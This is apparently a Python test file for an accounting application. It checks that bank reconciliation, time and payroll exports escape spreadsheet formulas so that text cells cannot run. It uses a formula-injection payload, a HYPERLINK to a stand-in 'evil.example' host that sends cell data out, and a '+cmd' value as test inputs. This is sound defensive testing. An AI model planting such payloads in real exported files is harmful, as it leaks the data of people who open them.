"""A file a person opens in a spreadsheet runs nothing somebody else typed (POST-A-968; `domain/spreadsheet_file.py` says why).

The bank reconciliation's file carried the bank's own narration, which holds whatever the payer wrote as the UPI remark: `=HYPERLINK(...)` in one was a live cell on
the CA's machine. Six files had made a rule of their own for it and five had none.
"""
from __future__ import annotations

import ast
import csv
import io
import json
from pathlib import Path

import pytest

from domain import spreadsheet_file as sf

API = Path(__file__).resolve().parents[1]
VECTORS = json.loads((API.parents[1] / "shared" / "spreadsheet-cell-vectors.json").read_text(encoding="utf-8"))["cells"]
ATTACK = '=HYPERLINK("http://evil.example/?x="&A1,"click")'

#: A `csv.writer` of its own, and why.
MAY_WRITE_ITS_OWN = {
    "domain/spreadsheet_file.py": "the door itself",
    "domain/payroll/bank_advice.py": "the bank's own system reads it, and a character added to an employee's name is another name there",
    "services/client_books_export_service.py": "it counts the cells it marked for the manifest; `would_run` decides them",
}


@pytest.mark.parametrize("typed,written", VECTORS)
def test_text_a_spreadsheet_would_run_gets_an_apostrophe_and_a_figure_keeps_its_minus(typed, written):
    assert sf.safe_cell(typed) == written


def test_a_number_and_nothing_are_written_as_they_are():
    out = io.StringIO()
    sf.safe_writer(out).writerows([[-5, 1.5, None, True, ATTACK]])
    assert next(csv.reader(io.StringIO(out.getvalue()))) == ["-5", "1.5", "", "True", "'" + ATTACK]


def _own_writers(tree: ast.AST) -> int:
    """`csv.writer(` and `csv.DictWriter(`, whatever the module was imported as."""
    return sum(1 for n in ast.walk(tree) if isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute) and n.func.attr in ("writer", "DictWriter")
               and isinstance(n.func.value, ast.Name) and n.func.value.id.strip("_") == "csv")


def test_every_csv_goes_through_the_one_writer_or_says_why_not():
    found = {}
    for folder in ("core", "middleware", "domain", "jobs", "routers", "services"):
        for path in (API / folder).rglob("*.py"):
            if _own_writers(ast.parse(path.read_text(encoding="utf-8"))):
                found[path.relative_to(API).as_posix()] = True
    assert set(found) == set(MAY_WRITE_ITS_OWN), "use `domain.spreadsheet_file.safe_writer`, or name the file in MAY_WRITE_ITS_OWN with the reason its bytes must stay"
    assert _own_writers(ast.parse("import csv as _csv\n_csv.writer(out)")) == 1


def test_every_workbook_keeps_its_text_as_text_before_it_is_saved():
    made = {p.relative_to(API).as_posix(): p.read_text(encoding="utf-8") for f in ("domain", "routers", "services") for p in (API / f).rglob("*.py")}
    made = {name: text for name, text in made.items() if any(
        isinstance(n, ast.Call) and getattr(n.func, "id", getattr(n.func, "attr", "")) == "Workbook" for n in ast.walk(ast.parse(text)))}
    assert len(made) >= 2, "the scan has gone blind"
    assert not [name for name, text in made.items() if "keep_text_as_text(" not in text]


# ── the files that had no rule ───────────────────────────────────────────────

def test_the_bank_reconciliation_file_does_not_run_a_payers_remark(monkeypatch):
    from services.bank_reconciliation_service import BankReconciliationService
    line = {"transaction_date": "2026-09-05", "description": ATTACK, "reference_no": "+cmd", "debit_paise": 0, "credit_paise": 100, "posted_journal_id": None,
            "exception_reason": None}
    figures = {k: -100 for k in ("opening_balance_paise", "deposits_paise", "withdrawals_paise", "adjustments_paise", "reconciled_book_balance_paise",
                                 "statement_closing_balance_paise", "difference_paise")}
    report = {"summary": figures, "ties_out": True, "reconciled": [line], "reconciliation": {
        "bank_account_id": "b1", "account_no": "001", "statement_start_date": "2026-09-01", "statement_end_date": "2026-09-30", "status": "draft", "adjustments_reason": None}}
    service = BankReconciliationService.__new__(BankReconciliationService)
    monkeypatch.setattr(service, "report", lambda *a: report, raising=False)
    rows = list(csv.reader(io.StringIO(service.report_csv(None, "f1", "r1"))))
    said = next(r for r in rows if r and r[0] == "reconciled")
    assert said[2:5] == ["'" + ATTACK, "'+cmd", "0.00"]
    # A figure below nothing is still a figure, and no heading of the file's own is one a spreadsheet would run.
    assert ["Reconciled book balance", "-1.00"] in rows and not [r[0] for r in rows if r and sf.would_run(r[0])]


def test_the_time_files_do_not_run_a_description():
    from openpyxl import load_workbook

    from services.time_export_service import EXPORT_COLUMNS, rows_to_csv, rows_to_xlsx
    row = {**{name: "" for name in EXPORT_COLUMNS}, "description": ATTACK, "duration_minutes": 30}
    at = EXPORT_COLUMNS.index("description")
    assert list(csv.reader(io.StringIO(rows_to_csv([row]).decode("utf-8-sig"))))[1][at] == "'" + ATTACK
    cell = load_workbook(io.BytesIO(rows_to_xlsx([row]))).active.cell(row=2, column=at + 1)
    assert (cell.data_type, cell.value, cell.quotePrefix) == ("s", ATTACK, True)


def test_the_payroll_register_does_not_run_a_name():
    from domain.payroll import register
    rows = list(csv.reader(io.StringIO(register.to_csv([{"payroll_employees": {"name": ATTACK}}]).decode("utf-8-sig"))))
    assert "'" + ATTACK in rows[1]
